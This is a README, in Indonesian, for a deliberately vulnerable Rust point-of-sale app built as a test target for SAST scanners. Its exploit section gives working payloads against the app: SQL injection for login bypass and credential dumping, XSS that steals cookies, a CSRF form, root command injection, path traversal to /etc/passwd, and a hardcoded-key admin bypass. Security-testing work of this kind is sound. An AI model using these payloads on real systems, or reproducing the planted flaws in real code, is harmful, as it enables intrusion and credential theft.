# 🛒 Kasir App — Deliberately Vulnerable (SAST Test Target).

Aplikasi kasir (point-of-sale) **sederhana** yang ditulis dalam **Rust** (Axum + SQLite)
dan **SENGAJA dibuat rentan**. Dibuat sebagai **target uji untuk tool SAST**
(Static Application Security Testing) / code scanner, serupa DVWA / WebGoat tapi untuk ekosistem Rust.

> ⚠️ **PERINGATAN KERAS**
> Aplikasi ini penuh celah keamanan **by design**. Command injection berjalan **sebagai root**
> di dalam container. **JANGAN** pernah deploy ke produksi, VPS publik, atau jaringan yang
> bisa diakses orang lain. Jalankan hanya di lingkungan terisolasi (localhost / lab).

---

## 🚀 Menjalankan

### Docker Compose (disarankan)
```bash
docker compose up --build
# buka http://localhost:8080
```

### Docker manual
```bash
docker build -t kasir-app-vulnerable .
docker run --rm -p 8080:8080 kasir-app-vulnerable
```

### Lokal (butuh Rust >= 1.85)
```bash
cargo run --release
# listen di 0.0.0.0:8080
```

**Akun seed:**

| username | password | role    |
|----------|----------|---------|
| admin    | admin123 | admin   |
| kasir1   | password | cashier |

---

## 📁 Struktur

```
kasir_app/
├── Cargo.toml
├── Dockerfile              # multi-stage, runtime trixie-slim (butuh sh -> demo cmd injection)
├── docker-compose.yml
└── src/
    ├── main.rs             # router + session lemah + bind 0.0.0.0
    ├── db.rs               # query SQL dirangkai string (SQLi) + secret hardcoded
    └── handlers.rs         # XSS, CSRF, command injection, path traversal, IDOR
```

---

## 🎯 Peta Kerentanan (untuk validasi hasil SAST)

Setiap celah diberi komentar `// [VULN: ...]` di source agar mudah dicocokkan dengan temuan scanner.

| # | Kerentanan | CWE | Lokasi | Fungsi |
|---|------------|-----|--------|--------|
| 1 | **SQL Injection** (login) | CWE-89 | [src/db.rs](src/db.rs) | `login_insecure` |
| 2 | **SQL Injection** (search) | CWE-89 | [src/db.rs](src/db.rs) | `search_products_insecure` |
| 3 | **SQL Injection** (insert, multi-statement) | CWE-89 | [src/db.rs](src/db.rs) | `add_product_insecure` |
| 4 | **SQL Injection** (IDOR id) | CWE-89 | [src/db.rs](src/db.rs) | `get_transaction_any` |
| 5 | **Reflected XSS** | CWE-79 | [src/handlers.rs](src/handlers.rs) | `dashboard` (param `q`) |
| 6 | **Stored XSS** | CWE-79 | [src/handlers.rs](src/handlers.rs) | `dashboard` (nama produk) |
| 7 | **CSRF / XSRF** (tanpa token) | CWE-352 | [src/handlers.rs](src/handlers.rs) | `add_product`, `checkout` |
| 8 | **OS Command Injection** | CWE-78 | [src/handlers.rs](src/handlers.rs) | `receipt` (param `note`) |
| 9 | **Path Traversal** | CWE-22 | [src/handlers.rs](src/handlers.rs) | `report` (param `file`) |
| 10 | **IDOR / Broken Access Control** | CWE-639 | [src/handlers.rs](src/handlers.rs) | `view_transaction` |
| 11 | **Hardcoded Credentials / Secrets** | CWE-798 | [src/db.rs](src/db.rs) | `ADMIN_PASSWORD`, `API_KEY`, `SESSION_SECRET` |
| 12 | **Plaintext Password Storage** | CWE-256 | [src/db.rs](src/db.rs) | tabel `users` |
| 13 | **Insecure Session Cookie** (no HttpOnly/Secure/SameSite, token = username) | CWE-614 / CWE-384 | [src/handlers.rs](src/handlers.rs) | `make_session_cookie` |
| 14 | **Sensitive Info Disclosure** (error SQL & path mentah) | CWE-209 | [src/handlers.rs](src/handlers.rs) | `dashboard`, `report` |
| 15 | **Missing Authentication/Authorization** | CWE-306 | [src/handlers.rs](src/handlers.rs) | `add_product`, `receipt`, `report`, `admin` |
| 16 | **Auth Bypass via hardcoded key** | CWE-798 | [src/handlers.rs](src/handlers.rs) | `admin` (param `key`) |

---

## 💥 Cara Exploit (sudah diverifikasi berjalan)

Asumsikan app di `http://localhost:8080`.

### 1. SQL Injection — Auth Bypass (login)
Query: `SELECT ... WHERE username = '<input>' AND password = '<input>'`
```bash
curl -i -X POST http://localhost:8080/login \
  --data-urlencode "username=admin' -- " \
  --data-urlencode "password=apasaja"
```
➡️ Respon `303` + `Set-Cookie: session=admin` → login sebagai admin tanpa tahu password.

### 2. SQL Injection — Bocorkan kredensial via UNION (search)
Query: `... WHERE name LIKE '%<input>%'`
```bash
curl "http://localhost:8080/dashboard?q=xxx' UNION SELECT id,username||':'||password,0,0 FROM users-- "
```
➡️ Tabel hasil memuat `admin:admin123` dan `kasir1:password`.

Picu error SQL mentah (info disclosure):
```bash
curl "http://localhost:8080/dashboard?q=%27"
# DB ERROR: unrecognized token: "'" in SELECT id, name, price, stock FROM products WHERE name LIKE '%'%'
```

### 3. Reflected XSS
```bash
curl "http://localhost:8080/dashboard?q=<script>alert(1)</script>"
```
➡️ Payload dipantulkan apa adanya ke HTML: `Hasil pencarian untuk: <script>alert(1)</script>`.
Buka URL yang sama di browser → script dieksekusi.

### 4. Stored XSS (lewat nama produk)
```bash
curl -X POST http://localhost:8080/products \
  --data-urlencode "name=<img src=x onerror=alert(document.cookie)>" \
  --data-urlencode "price=1000"
curl "http://localhost:8080/dashboard"   # payload tersimpan & dieksekusi tiap render
```

### 5. CSRF / XSRF
Endpoint `POST /products` dan `POST /checkout` **tidak** punya token anti-CSRF dan cookie
tanpa `SameSite`. Halaman jahat cukup auto-submit form:
```html
<form action="http://localhost:8080/products" method="POST">
  <input name="name" value="HACKED"><input name="price" value="0">
</form>
<script>document.forms[0].submit()</script>
```
➡️ Korban yang sedang login akan menambah produk tanpa sadar.

### 6. OS Command Injection (jalan sebagai root!)
Endpoint `/receipt` menjalankan `sh -c "echo 'STRUK: <note>'"`. Breakout dari kutip tunggal:
```bash
curl -G "http://localhost:8080/receipt" --data-urlencode "note='; id; echo '"
# STRUK:
# uid=0(root) gid=0(root) groups=0(root)

curl -G "http://localhost:8080/receipt" --data-urlencode "note='; cat /etc/passwd; echo '"
```

### 7. Path Traversal
```bash
curl "http://localhost:8080/report?file=../../../../etc/passwd"
# root:x:0:0:root:/root:/bin/bash ...
```

### 8. IDOR / Broken Access Control
```bash
# baca transaksi milik user lain tanpa otorisasi
curl "http://localhost:8080/transactions/1"
# bahkan SQLi di parameter id:
curl "http://localhost:8080/transactions/0 OR 1=1"
```

### 9. Auth Bypass + Secret Disclosure (admin)
```bash
curl "http://localhost:8080/admin?key=s3cr3t-k4sir-2024"
# membocorkan API_KEY dan admin password (hardcoded di source)
```

---

## ✅ Checklist untuk tim SAST

Tool SAST yang baik **minimal** harus menandai:

- [ ] Taint: input HTTP (`query`, `body`, `cookie`, `Path`) → sink SQL (`format!` → `prepare`/`execute_batch`)
- [ ] Taint: input HTTP → sink `std::process::Command` (`sh -c`)
- [ ] Taint: input HTTP → sink `std::fs::read_to_string` (path)
- [ ] Taint: input HTTP → sink HTML response (`format!` ke `Html<String>`) tanpa encoding
- [ ] Deteksi secret hardcoded (`sk_live_...`, password literal)
- [ ] Deteksi cookie tanpa flag `HttpOnly`/`Secure`/`SameSite`
- [ ] Deteksi penyimpanan password plaintext

**Catatan false-negative umum:** banyak scanner Rust hanya mengenali `rusqlite`/`sqlx`
parameterized API dan **melewatkan** rangkaian `format!` → `conn.prepare()`. File ini sengaja
memakai pola itu untuk menguji apakah scanner Anda mendeteksinya.

---

## 🔒 Versi "aman" (sebagai pembanding, TIDAK diimplementasikan di sini)

| Vuln | Perbaikan benar |
|------|-----------------|
| SQLi | Parameter binding: `conn.prepare("... WHERE name LIKE ?1")` + `params![q]` |
| XSS | HTML-escape semua output (mis. `askama`/`maud` auto-escape) |
| CSRF | Token anti-CSRF per-sesi + cookie `SameSite=Strict` |
| Cmd injection | Hindari shell; `Command::new("printf").arg(note)` tanpa `sh -c` |
| Path traversal | Canonicalize + pastikan di bawah base dir; whitelist nama file |
| Secrets | Ambil dari env var / secret manager, jangan di source |
| Password | `argon2`/`bcrypt` hashing, bukan plaintext |
| Session | Token acak ditandatangani + `HttpOnly; Secure; SameSite` |

---

## 🧩 Modul tambahan multi-bahasa (untuk uji SAST + SCA)

Backend Rust saja tidak cukup untuk menguji seluruh kemampuan scanner: **Cargo/crates.io
bukan package manager yang didukung oleh Checkmarx SCA**, dan ekosistem Rust belum punya
daftar framework pada tabel dukungan scanner. Karena itu ditambahkan dua modul pendamping
yang memakai bahasa dengan dukungan penuh (termasuk Exploitable Path):

| Direktori | Bahasa | Manifest SCA | Tujuan |
|-----------|--------|--------------|--------|
| `web/` | Node.js (Express) | `web/package.json` (NPM) | Alur data 3 lapis untuk Attack Vector & Best Fix Location |
| `reporting/` | Python (Flask) | `reporting/requirements.txt` (PIP) | Alur data 3 lapis + deserialisasi tidak aman, debug mode |

Kedua modul memakai dependency versi lawas secara sengaja agar SCA menghasilkan temuan
CVE, risiko lisensi, dan rekomendasi upgrade.

Peta lengkap kerentanan, alur data berlapis, dan skenario perbandingan scan ada di
[`SKENARIO-UJI-SAST.md`](SKENARIO-UJI-SAST.md).

> Seluruh modul tambahan ini juga **sengaja rentan**. Jangan dijalankan di jaringan produksi.

## CI/CD: Checkmarx One SAST

`.github/workflows/checkmarx-one.yml` memindai source pada push/PR ke `main`, atau lewat
**Actions → Checkmarx One SAST → Run workflow**. Workflow memakai CLI resmi Checkmarx One
versi 2.3.73 dengan SHA-256 yang diverifikasi sebelum dijalankan. Hasil scan ditautkan
di log Actions; preset `Checkmarx Default` dan scanner SAST sama dengan uji manual.

Sebelum menjalankan workflow, buat **repository secret** `CX_API_KEY` dari API key
Checkmarx One untuk tenant `sng_partners` pada **Settings → Secrets and variables → Actions**.
Gunakan key baru khusus CI dengan akses sesempit mungkin; jangan commit key ke repo.
Key yang pernah dikirim lewat chat untuk uji manual **harus dirotasi**, jangan dipakai
untuk pipeline. PR dari fork tidak dijalankan karena tidak menerima repository secret.

Workflow ini membuktikan integrasi GitHub Actions dan scan SAST, **bukan** PR decoration,
SARIF ke GitHub Security, SCA, atau break-build berbasis threshold. Fitur tersebut
memerlukan langkah dan bukti terpisah.
